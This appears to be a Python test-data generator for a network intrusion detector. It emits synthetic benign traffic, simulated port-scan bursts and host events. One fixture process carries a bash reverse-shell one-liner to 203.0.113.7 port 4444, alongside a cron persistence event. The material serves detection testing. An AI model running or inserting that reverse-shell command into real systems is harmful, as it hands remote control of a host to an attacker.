"""Synthetic FlowRecord generator for testing without root or nfstream.

Produces a benign mix (DNS + HTTPS + a bit of HTTP/NTP) from 192.168.1.x hosts, and every
``scan_every_s`` seconds a vertical port-scan burst: one source probing ``scan_ports`` distinct
ports on a single LAN target with tiny SYN-only flows.
"""

from __future__ import annotations

import random
import time
from collections.abc import Callable, Iterator

_DNS_SERVERS = ["192.168.1.1", "1.1.1.1", "8.8.8.8"]
_HTTPS_SITES = [
    ("142.250.74.110", "www.google.com", "TLS.Google"),
    ("151.101.1.140", "www.reddit.com", "TLS.Reddit"),
    ("13.107.42.14", "login.microsoftonline.com", "TLS.Microsoft"),
    ("104.16.132.229", "cdn.cloudflare.net", "TLS.Cloudflare"),
    ("52.94.236.248", "www.amazon.com", "TLS.Amazon"),
    ("31.13.71.36", "www.facebook.com", "TLS.Facebook"),
    ("17.253.144.10", "www.apple.com", "TLS.Apple"),
]
_COMMON_SCAN_PORTS = [
    21,
    22,
    23,
    25,
    53,
    80,
    110,
    111,
    135,
    139,
    143,
    443,
    445,
    993,
    995,
    1723,
    3306,
    3389,
    5900,
    8080,
    8443,
    8888,
    5432,
    6379,
    27017,
    9200,
    1433,
    1521,
    2049,
    5060,
    161,
    389,
    636,
]


def _stats(rng: random.Random, sizes: list[int], span_ms: int) -> dict[str, float]:
    n = len(sizes)
    mean = sum(sizes) / n
    var = sum((s - mean) ** 2 for s in sizes) / n
    piat_mean = span_ms / max(n - 1, 1)
    return {
        "min_ps": float(min(sizes)),
        "mean_ps": round(mean, 3),
        "stddev_ps": round(var**0.5, 3),
        "max_ps": float(max(sizes)),
        "min_piat_ms": 0.0 if n < 2 else float(rng.randint(0, int(piat_mean))),
        "mean_piat_ms": round(piat_mean if n > 1 else 0.0, 3),
        "stddev_piat_ms": round(piat_mean * rng.uniform(0.1, 0.9) if n > 1 else 0.0, 3),
        "max_piat_ms": float(int(piat_mean * rng.uniform(1.0, 3.0)) if n > 1 else 0),
    }


def _make_record(
    rng: random.Random,
    *,
    start_ms: int,
    src_ip: str,
    src_port: int,
    dst_ip: str,
    dst_port: int,
    protocol: int,
    up_pkts: int,
    down_pkts: int,
    up_size: tuple[int, int],
    down_size: tuple[int, int],
    duration_ms: int,
    app: str | None,
    sni: str | None,
    flags: dict[str, int] | None = None,
) -> dict:
    up = [rng.randint(*up_size) for _ in range(up_pkts)]
    down = [rng.randint(*down_size) for _ in range(down_pkts)]
    both = up + down
    features: dict[str, float | int] = {}
    for prefix, sizes in (("bidirectional", both), ("src2dst", up), ("dst2src", down)):
        if sizes:
            for k, v in _stats(rng, sizes, duration_ms).items():
                features[f"{prefix}_{k}"] = v
    for flag, count in (flags or {}).items():
        features[f"bidirectional_{flag}_packets"] = count
    rec = {
        "flow_start_ms": start_ms,
        "flow_end_ms": start_ms + duration_ms,
        "src_ip": src_ip,
        "src_port": src_port,
        "dst_ip": dst_ip,
        "dst_port": dst_port,
        "protocol": protocol,
        "ip_version": 4,
        "src_mac": "02:00:00:00:01:%02x" % (int(src_ip.rsplit(".", 1)[1]) % 256),
        "bidirectional_packets": len(both),
        "bidirectional_bytes": sum(both),
        "src2dst_packets": len(up),
        "src2dst_bytes": sum(up),
        "dst2src_packets": len(down),
        "dst2src_bytes": sum(down),
        "duration_ms": duration_ms,
        "features": features,
    }
    if app:
        rec["application_name"] = app
    if sni:
        rec["requested_server_name"] = sni
    return rec


def benign_flow(rng: random.Random, now_ms: int) -> dict:
    host = f"192.168.1.{rng.randint(10, 60)}"
    sport = rng.randint(32768, 60999)
    kind = rng.random()
    if kind < 0.45:
        dst = rng.choice(_DNS_SERVERS)
        _, sni, _ = rng.choice(_HTTPS_SITES)
        d = rng.randint(1, 40)
        return _make_record(
            rng,
            start_ms=now_ms - d,
            src_ip=host,
            src_port=sport,
            dst_ip=dst,
            dst_port=53,
            protocol=17,
            up_pkts=1,
            down_pkts=1,
            up_size=(60, 90),
            down_size=(90, 300),
            duration_ms=d,
            app="DNS",
            sni=sni,
        )
    if kind < 0.92:
        dst, sni, app = rng.choice(_HTTPS_SITES)
        d = rng.randint(200, 30_000)
        up_p, down_p = rng.randint(8, 40), rng.randint(10, 120)
        return _make_record(
            rng,
            start_ms=now_ms - d,
            src_ip=host,
            src_port=sport,
            dst_ip=dst,
            dst_port=443,
            protocol=6,
            up_pkts=up_p,
            down_pkts=down_p,
            up_size=(54, 600),
            down_size=(60, 1500),
            duration_ms=d,
            app=app,
            sni=sni,
            flags={"syn": 2, "ack": up_p + down_p - 1, "psh": rng.randint(2, 10), "fin": 2},
        )
    if kind < 0.97:
        d = rng.randint(50, 2000)
        return _make_record(
            rng,
            start_ms=now_ms - d,
            src_ip=host,
            src_port=sport,
            dst_ip="93.184.216.34",
            dst_port=80,
            protocol=6,
            up_pkts=5,
            down_pkts=6,
            up_size=(54, 500),
            down_size=(60, 1500),
            duration_ms=d,
            app="HTTP",
            sni="example.com",
            flags={"syn": 2, "ack": 10, "psh": 2, "fin": 2},
        )
    d = rng.randint(5, 80)
    return _make_record(
        rng,
        start_ms=now_ms - d,
        src_ip=host,
        src_port=123,
        dst_ip="162.159.200.1",
        dst_port=123,
        protocol=17,
        up_pkts=1,
        down_pkts=1,
        up_size=(90, 90),
        down_size=(90, 90),
        duration_ms=d,
        app="NTP",
        sni=None,
    )


def scan_burst(rng: random.Random, now_ms: int, n_ports: int = 30) -> list[dict]:
    """A vertical port scan: one source, one target, ``n_ports`` distinct destination ports."""
    attacker = f"192.168.1.{rng.randint(200, 250)}"
    target = f"192.168.1.{rng.randint(2, 9)}"
    pool = list(_COMMON_SCAN_PORTS)
    while len(pool) < n_ports:
        p = rng.randint(1, 65535)
        if p not in pool:
            pool.append(p)
    ports = rng.sample(pool, n_ports)
    sport = rng.randint(40000, 60000)
    out = []
    for i, port in enumerate(ports):
        open_port = rng.random() < 0.1
        out.append(
            _make_record(
                rng,
                start_ms=now_ms + i * 3,
                src_ip=attacker,
                src_port=sport,
                dst_ip=target,
                dst_port=port,
                protocol=6,
                up_pkts=1 if not open_port else 2,
                down_pkts=1,
                up_size=(58, 60),
                down_size=(54, 60),
                duration_ms=rng.randint(0, 3),
                app="Unknown",
                sni=None,
                flags={"syn": 2 if open_port else 1, "rst": 1 if not open_port else 1, "ack": 1},
            )
        )
    return out


def generate(
    rate: float = 20.0,
    seed: int | None = None,
    scan_every_s: float = 60.0,
    scan_ports: int = 30,
    first_scan_after_s: float = 5.0,
    clock: Callable[[], float] = time.time,
    sleep: Callable[[float], None] | None = time.sleep,
    limit: int | None = None,
) -> Iterator[dict]:
    """Yield synthetic FlowRecords at roughly ``rate`` flows/second (no sleep if sleep=None).

    The first scan burst of ``scan_ports`` flows is emitted ``first_scan_after_s`` seconds after
    start (so demos/e2e see an alert quickly), then every ``scan_every_s`` seconds (of the
    generator's virtual/real clock). Deterministic content for a given seed when ``clock`` is
    deterministic.
    """
    rng = random.Random(seed)
    interval = 1.0 / rate if rate > 0 else 0.0
    emitted = 0
    start = clock()
    last_scan = start - scan_every_s + min(first_scan_after_s, scan_every_s)
    virtual = start
    while limit is None or emitted < limit:
        now = clock() if sleep is not None else virtual
        if now - last_scan >= scan_every_s:
            last_scan = now
            for rec in scan_burst(rng, int(now * 1000), scan_ports):
                yield rec
                emitted += 1
                if limit is not None and emitted >= limit:
                    return
        yield benign_flow(rng, int(now * 1000))
        emitted += 1
        if sleep is not None and interval:
            sleep(interval)
        virtual += interval


def host_events(seed: int | None = None, now_ms: int | None = None) -> list[dict]:
    """A small batch of synthetic HostEvents: benign processes plus one suspicious shell."""
    rng = random.Random(seed)
    t = now_ms or int(time.time() * 1000)

    def proc(name, exe, parent, chain, **kw):
        pid = rng.randint(2000, 40000)
        ev = {
            "ts_ms": t,
            "kind": "process",
            "source": "poll",
            "pid": pid,
            "ppid": 1,
            "start_ms": t - 5000,
            "name": name,
            "exe": exe,
            "exe_deleted": False,
            "cmdline": exe,
            "argc": 1,
            "uid": 1000,
            "user": "demo",
            "mnt_ns_host": True,
            "parent_name": parent,
            "parent_chain": chain,
            "threads": 4,
            "cpu_pct": 1.0,
            "rss_mb": 20.0,
            "num_fds": 8,
            "open_files": [],
            "connections": [],
            "children": 0,
        }
        ev.update(kw)
        return ev

    return [
        proc("sshd", "/usr/sbin/sshd", "systemd", ["systemd"]),
        proc("python3", "/usr/bin/python3", "bash", ["bash", "sshd"]),
        proc(
            "bash",
            "/tmp/.x/bash",
            "nginx",
            ["nginx", "systemd"],
            exe_deleted=True,
            cmdline="bash -i >& /dev/tcp/203.0.113.7/4444 0>&1",
            connections=[
                {
                    "proto": "tcp",
                    "laddr": "10.0.0.5",
                    "lport": 41234,
                    "raddr": "203.0.113.7",
                    "rport": 4444,
                    "status": "ESTABLISHED",
                }
            ],
        ),
        {
            "ts_ms": t,
            "kind": "file",
            "path": "/etc/cron.d/updater",
            "change": "created",
            "category": "persistence",
            "sha256": "0" * 64,
            "size": 80,
            "mode": "0o644",
            "uid": 0,
            "executable": False,
        },
    ]
